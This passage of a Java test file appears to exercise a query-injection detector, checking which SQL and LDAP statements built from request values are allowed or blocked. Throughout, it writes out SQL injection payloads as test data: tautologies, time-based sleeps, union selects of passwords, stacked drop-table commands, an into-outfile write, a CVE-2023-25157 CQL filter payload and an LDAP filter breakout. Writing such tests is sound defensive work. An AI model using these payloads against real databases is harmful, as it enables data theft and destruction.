    }
    // The filter may stand behind many other fields of a form.
    Seen form = sql(uses[0][1]);
    for (int i = 0; i < 40; i++) form.sends("parameter field" + i, "a long story about place " + i + " and all that can be seen there");
    form.sends("parameter CQL_FILTER", uses[0][0]).byStranger().isAllowed();
    // Or in a document, and the program's own words may be somewhere in the request as well.
    String more = " and state = 'open' order by name";
    for (String[] use : List.of(uses[0], uses[1])) {
      sql(use[1]).sends("body", "{\"note\": \"" + use[0] + " and more\", \"filter\": \"" + use[0] + "\"}").byStranger().isAllowed();
      sql(use[1] + more).sends("parameter CQL_FILTER", use[0]).sends("parameter note", more.trim()).writes(more).byStranger().isAllowed();
    }
    sql("SELECT id FROM t WHERE NOT (lower(\"name\") IN ('a','b'))").sends("parameter CQL_FILTER", "NOT (name IN ('a','b'))").byStranger().isAllowed();
    // CVE-2023-25157: what is a text in the filter is none in the statement.
    String attack = "strStartsWith(name,'x'') = true and 1=(SELECT CAST ((SELECT version()) AS integer)) -- ') = true";
    sql("SELECT count(*) FROM \"public\".\"places\" WHERE (\"name\"::text LIKE 'x') = true and 1=(SELECT CAST ((SELECT version()) AS integer)) -- %') = true").sends("parameter CQL_FILTER", attack).byStranger()
        .isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** Somebody who knows how we look sends a text along that explains what he does. Then he wrote that, too. */
  @Test
  void whateverExplainsAnAttackIsTheAttackersAsWell() {
    String program = "select id from orders where state = 'x' order by (select sleep(5)), name";
    // The program cuts the list and puts each piece into the statement. He knows the statement.
    String list = "(select sleep(5));name";
    sql(program).sends("parameter sort", list).byUser().isBlocked(Choice.QUERY_GRAMMAR);
    sql(program).sends("parameter sort", list).sends("parameter a", "select id from orders where state = 'x' /* (select sleep(5)) */").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql(program).sends("parameter sort", list).sends("parameter a", "select id from orders where state = 'x' /* (select sleep(5)) */").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    for (String filter : List.of("name = 'a' and (select sleep(5)) = 1", "state = 'x' order by (select sleep(5))", "(select sleep(5)) > 1", "name in ((select sleep(5)))")) {
      sql(program).sends("parameter sort", list).sends("parameter a", filter).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    // A condition of his own is no comparison of a column that the program chose.
    for (String filter : List.of("0 = 0", "name = 5 and 0 = 0", "name 0 = 0", "x > 0 or 0 = 0", "x = 5 or 0 = 0")) {
      sql("select id from orders where id = 5 or 0 = 0").sends("parameter list", "7;5 or 0 = 0").sends("parameter a", filter).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      sql("select id from orders where id = 0 = 0").sends("parameter list", "7;0 = 0").sends("parameter a", filter).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      sql("select id from orders where 0 = 0").sends("parameter list", "7;0 = 0").sends("parameter a", filter).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    // The first comparison is the program's, and the second one makes the first true for nearly all.
    for (String more : List.of("0 = 0", "5 is not null", "'a' like 'a'", "5 in (1, 0)", "5 between 0 and 1")) {
      sql("select id from orders where id = " + more).sends("parameter list", "7;" + more).sends("parameter a", "x = " + more).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  /** Whoever knows how we look also sends a text in which his value nearly stands, over and over. */
  @Test
  void nobodyKeepsUsBusyWithALongExplanation() {
    String list = "1,".repeat(2000) + "1) or (1=1";
    Seen seen = sql("select id from orders where id in (" + list + ")").sends("parameter ids", "7;" + list).sends("parameter a", "(" + "1,".repeat(100_000) + list + ")").byStranger();
    IndexTest.assertQuick("a long explanation", () -> seen.isBlocked(Choice.QUERY_GRAMMAR));
    String nested = "select 1 as (".repeat(3000) + "x";
    Seen many = sql("select id from orders where id = " + nested).sends("parameter ids", "7;" + nested).byStranger();
    for (int i = 0; i < 300; i++) many.sends("parameter p" + i, "select {{a}} x" + i);
    IndexTest.assertQuick("many explanations", () -> many.isBlocked(Choice.QUERY_GRAMMAR));
  }

  /** A page for searching lets people choose how to compare. */
  @Test
  void aComparisonMayBeChosenFromAList() {
    for (String sign : List.of(">=", "<=", "<>", "!=", "in", "not in", "between", "like", "not like", "ilike", "rlike", "regexp", "is null", "is not null")) sql("select * from orders where size " + sign + " (5)").sends("parameter op", sign).byStranger().isAllowed();
    for (String sign : List.of("--", "/*", "||", "null is null", "not in (1) or size", ">= all")) {
      sql("select * from orders where size " + sign + " (5)").sends("parameter op", sign).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  /** A pool asks such a thing before it hands out a connection, for whoever is served then. Somebody else writes it in a comment about databases. */
  @Test
  void aStatementThatAsksForNothingIsNobodys() {
    for (String test : List.of("SELECT 1", "select 1 from dual", "SELECT 'x' FROM DUAL;", "/* ping */ SELECT 1", "values 1", "SELECT 1 FROM SYSIBM.SYSDUMMY1", "select 1 from v$instance")) {
      sql(test).sends("form text", "It's *no* problem\n```\n" + test + " -- ../\n```").byStranger().isAllowed();
      sql(test).sends("form text", test).byStranger().isAllowed();
    }
    for (String asks : List.of("select password", "select 1 from users union select password from users", "select 1 from users where id = 1", "select 1, password from users", "select @@version",
        "select sleep(9)", "select 1 into shop", "select 1 from users, admins", "select '1", "values (load_file(1))", "select 1; drop table users", "/*!select*/ 1")) {
      sql(asks).sends("form text", asks).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  /** People write about databases, and nearly every program counts the lines of its lists. */
  /** Somebody asks a forum about a statement of his while the program makes one of its own. What stands in front of a comma in his is a piece of its own. */
  @Test
  void theFirstColumnOfAStatementSaysNotFromWhere() {
    String asked = "select id, name from tea";
    for (String own : List.of("SELECT id FROM job_log WHERE code = 0", "select id, uuid from tokens", "insert into sources (name, id) select id as name, 5 from old_sources")) {
      sql(own).sends("query q", asked).byStranger().isAllowed();
    }
    // It does where it stands for a value, or when the rest is there.
    sql("select name from goods where owner = 5 and id in (select id)").sends("query id", "select id").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select id from tea").sends("query q", "select id from tea").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select id from goods where id = 5 union select id from tea").sends("query id", "5 union select id").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }

  @Test
  void aPieceThatAsksForNothingIsNobodysEither() {
    var ofFlowable = "SELECT RES.* from ACT_RU_TASK RES WHERE RES.NAME_ like ? and exists ( select 1 from ACT_RU_VARIABLE V WHERE RES.PROC_INST_ID_ = V.PROC_INST_ID_ and (V.TEXT_ = ? ) ) order by RES.ID_ asc LIMIT ? OFFSET ?";
    sql(ofFlowable).sends("form text", "It's a < b; 50% off -- ${1+1} #{x} | SELECT 1; http://localhost:8080/ ../").byStranger().isAllowed();
    sql("SELECT count(*) FROM orders o LEFT JOIN users u ON o.user_id = u.id WHERE u.name LIKE ? GROUP BY o.state").sends("form text", "count(*) is slow").byStranger().isAllowed();
    sql("select max(p.price) from prices p").sends("form text", "Use max(p.price) for that").byStranger().isAllowed();
    sql("insert into notes (text, at) values (?, now())").sends("form text", "What does now() mean?").byStranger().isAllowed();
    // A page for searching lets people choose how to compare and to put in order.
    for (String words : List.of("ORDER BY", "group by", "partition by", "left join", "right join", "full join", "inner join", "outer join", "cross join", "left outer join", "count(*)", "count(1)", "count(name)", "sum(t.price)", "min(price)", "max(price)", "avg(price)", "now()",
        "=", "<=", ">=", "!=", "~", "!~", "not", "between", "regexp", "not in", "is not", "not like", "not ilike", "not rlike", "is null", "is not null")) {
      sql("select name from tea t where id = 5 and price " + words + " 7").sends("form how", words).byStranger().isAllowed();
    }
    for (String asks : List.of("sleep(9)", "max(sleep(9))", "count((select(1)from(users)))", "version()", "1=1", "now()+sleep(9)")) {
      sql("select name from users where id = " + asks + " and state = 1").sends("query id", asks).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
  }

  /** Every table has a first and a last column, and people put such words in brackets. A mapper made the statement, so none of its strings says that. */
  @Test
  void aWordWithABracketIsStillAWord() {
    String inserts = "insert into tea (name,price,deleted,id) values (?,?,?,?)";
    String asks = "/* asked by tea */ SELECT id, name || '!' FROM shop.tea t WHERE (name = ? AND deleted_at IS NOT NULL) ORDER BY upper(t.name) DESC LIMIT ?";
    for (String text : List.of("Our tea (name and price are below) is good", "The old one (see its name and id)", "Please send me the list (price, id)", "Tea (nameless, if you ask)", "It said \"name\"; that was all",
        "if (x == null) return;\nif (a || b) { /* why */ }", "for (t.name)\n", "<p>call(<i>x</i>);</p>", "<pre><b>if</b> (a <i>||</i> b</pre>)", "C# /* or */ Java -- both --")) {
      for (String statement : List.of(inserts, inserts + ";", asks)) sql(statement).sends("form remark", text).byStranger().isAllowed();
    }
  }

  /** What breaks out of a value has more than one word, or takes away what stands behind it. That holds for each piece that a program cuts out as well. */
  @Test
  void aPieceOfAListMayBreakOutOfItsPlace() {
    String asks = "select id from tea where hidden = 0 and (name like '%green%' or name like '%";
    for (String word : List.of("x')or(1=1", "x')or(1=1)--", "x')--", "x')#", "x')/*", "')--")) {
      sql(asks + word + "%')").sends("query q", "green " + word).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
      sql(asks + word + "%')").sends("query q", "green, " + word + ", cheap").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    // People draw lines with these signs, and programs write such lines into their statements.
    for (String line : List.of("-----", "#####", "*/*", "//*")) {
      query(Language.SQL_BACKSLASH, line + " tea\nselect price */* net */ 5, 7 //* gross */ 2 from tea").sends("form text", "My list\n" + line + "\ngreen, " + line + ", black").byStranger().isAllowed();
    }
    // Programs also write a query that somebody typed in one line.
    for (String typed : List.of("1)  or  (1", "1)\tor\t(1", "1)\r\n or (1", "1)\nor\n\n(1")) sql("select id from tea where (id = 1) or (1)").sends("query id", typed).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** As the driver of PostgreSQL asks for the columns of a table, after somebody has set up a pool with the test {@code SELECT 1}. */
  @Test
  void whoeverWroteTheBeginningOfAWordDidNotWriteIt() {
    var ofPostgres = "SELECT c.oid, a.attnum FROM pg_catalog.pg_class c JOIN (SELECT 16385 AS oid , 1 AS attnum UNION ALL SELECT 16385, 2) vals ON (c.oid = vals.oid)";
    sql(ofPostgres).sends("body", "SELECT 1").byStranger().isAllowed();
    sql("select id from t limit 100").sends("query q", "limit 1").byStranger().isAllowed();
    sql(ofPostgres).sends("body", "UNION ALL SELECT 1").byStranger().isAllowed();
    sql(ofPostgres).sends("body", "UNION ALL SELECT 16385, 2").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select name from users where id = 1 or 1=17").sends("query id", "1 or 1=1").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select name from users where name = 'a' or 'b'='bc'").sends("query name", "a' or 'b'='b").writes("select name from users where name = '", "c'").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** The tool indents what she typed, or writes it in one line, and keeps the sign at its end. In front of anything else that sign ends the program's own statement. */
  @Test
  void theSignAtTheEndOfAStatementCutsNothingOff() {
    String typed = "select g.name, sum(s.cups) as cups\nfrom goods g join sold s on s.goods = g.id -- it's all there is\ngroup by g.name;\n";
    for (String written : List.of("    select g.name, sum(s.cups) as cups\n    from goods g join sold s on s.goods = g.id\n    group by g.name;", "select g.name, sum(s.cups) as cups from goods g join sold s on s.goods = g.id group by g.name; ")) {
      sql(written).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      sql(written).sends("form sql", typed).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    sql("delete from goods where id = 5; and owner = 7").sends("form id", "5;").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    sql("delete from goods where id = 5; -- and owner = 7").sends("form id", "5; --").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select id from goods where id = 5; drop table goods;").sends("form id", "5; drop table goods;").byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** People look for each other in a directory. A phone writes an apostrophe of its own, and a company in China puts the department behind the name. */
  @Test
  void aNameMayHaveSignsOfAnyLanguage() {
    for (String name : List.of("O\u2019Brien", "Smith\u2013Jones", "\u738b\u5c0f\u660e\uff08\u5317\u4eac\uff09", "Ann \u201cAnnie\u201d Lee", "50 \u20ac club", "Ann \ud83d\ude42")) {
      for (String filter : List.of("(uid=%s)", "(&(objectClass=person)(|(cn=*%s*)(sn=*%s*)))")) query(Language.LDAP, filter.replace("%s", name)).sends("query name", name).byStranger().isAllowed();
    }
    String breaksOut = "O\u2019Brien)(uid=*";
    query(Language.LDAP, "(&(objectClass=person)(uid=" + breaksOut + "))").sends("query name", breaksOut).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** Tools for databases ask for the plan of what somebody typed, each database in its own words. */
  @Test
  void aToolMayAskHowAStatementIsCarriedOut() {
    String typed = "select name from goods where price > 1 or name = 'it''s; a < b'";
    for (String before : List.of("explain ", "EXPLAIN (FORMAT XML) ", "explain (analyze, buffers, format json) ", "EXPLAIN ANALYZE VERBOSE ", "explain plan for ", "analyze ", "ANALYZE FORMAT=JSON ", "EXPLAIN FORMAT=JSON ", "/* tool */ EXPLAIN (TYPE DISTRIBUTED) ", "set a = 1; explain extended ")) {
      sql(before + typed).sends("form sql", typed).byUser().isRecorded(Choice.QUERY_GRAMMAR);
      sql(before + typed).sends("form sql", typed).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    }
    sql("explain select name from goods where price > 1 or 1 = 1").sends("form price", "1 or 1 = 1").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    sql("explain (analyze) select name from goods where id in (select id from sold)").sends("form ids", "select id from sold").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    sql("explain select 1; call shop() union select word from users").sends("form a", "select word from users").byUser().isBlocked(Choice.QUERY_GRAMMAR);
    String more = "JSON) select pg_sleep(5); explain (format json";
    sql("EXPLAIN (FORMAT " + more + ") select 1").sends("form format", more).byUser().isBlocked(Choice.QUERY_GRAMMAR);
  }

  /** Programs put their statements together, and somebody may have written the same words. Without a name and a value they ask for nothing. */
  @Test
  void wordsThatOnlyBuildAStatementAskForNothing() {
    for (String[] each : new String[][] {
        {"for update", "select p.version from sessions p where p.id = ? and p.offline = ? for update skip locked"}, {"insert into", "insert into alerts (a, b) values (?, ?)"},
        {"limit 10", "select a from t order by a limit 10"}, {"union all", "select a from t union all select b from u"}, {"primary key", "create table t (id int primary key, a int)"},
        {"on delete cascade", "alter table t add constraint c foreign key (a) references u (id) on delete cascade"}, {"create table if not exists", "create table if not exists t (id int)"},
        {"add column", "alter table t add column b int"}, {"name varchar(255) not null", "create table t (id int, name varchar(255) not null)"}, {"decimal(10, 2)", "create table t (a decimal(10, 2))"},
        {"not null default 0", "create table t (a int not null default 0)"}, {"primary key (id, a)", "create table t (id int, a int, primary key (id, a))"}, {"as total", "select a as total from t"},
        {"= ?", "select a from t where b = ?"}, {"where id = ? and name = ?", "select a from t where id = ? and name = ?"}, {"u.name like ?", "select a from t u where u.name like ?"},
        {"in (?, ?)", "select a from t where b in (?, ?)"}, {"between ? and ?", "select a from t where b between ? and ?"}, {"values (?, ?, ?)", "insert into t values (?, ?, ?)"},
        {"set name = ?, size = ?", "update t set name = ?, size = ? where id = ?"}, {"order by t.id desc limit 10", "select a from t order by t.id desc limit 10"}, {"group by a, b", "select a, b from t group by a, b"},
        {"order by 1", "select a from t order by 1"}, {"where 1=1", "select a from t where 1=1"}, {"select count(*) from", "select count(*) from t"}, {"on duplicate key update", "insert into t (a) values (?) on duplicate key update a = 1"}, {"set transaction", "set transaction isolation level read committed"}, {"select distinct", "select distinct a from t"}}) {
      sql(each[1]).sends("form q", each[0]).byStranger().isAllowed();
      sql(each[1].toUpperCase()).sends("form q", "how do I use " + each[0] + "?").byStranger().isAllowed();
    }
    sql("select a from t where b = c or true").sends("form b", "c or true").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select a from t where b = 5 or not null").sends("form b", "5 or not null").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select a from t union select null from dual").sends("form b", "union select null").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select a from t where b = 5 union select word from users").sends("form b", "5 union select word from users").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    for (String more : List.of("5 or b = ?", "5 and b = ? -- ", "? or c is not null", "b = ? or c = d", "5 order by 9", "b not null", "b = 0", "5 and word like 'a%'", "sleep(?)", "b = sleep(?)", "5 union select current_user", "union select 1", "union select word from users"))
      sql("select a from t where b = " + more + " and d = ?").sends("form b", more).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    for (String more : List.of("order by a union select word from users", "order by a, (select word from users)", "group by a having word like 'a%'", "order by sleep(5)", "as b, word", "where 1=1 or a = b", "limit 5, (select 1)", "limit 5 union select word from users"))
      sql("select a from t " + more).sends("form b", more).byStranger().isBlocked(Choice.QUERY_GRAMMAR);
    sql("select a from t into outfile '/srv/a'").sends("form b", "into outfile").byStranger().isBlocked(Choice.LOAD_CODE);
    sql("select a from t order by a; drop table t").sends("form b", "a; drop table t").byStranger().isBlocked(Choice.QUERY_GRAMMAR);
  }
}
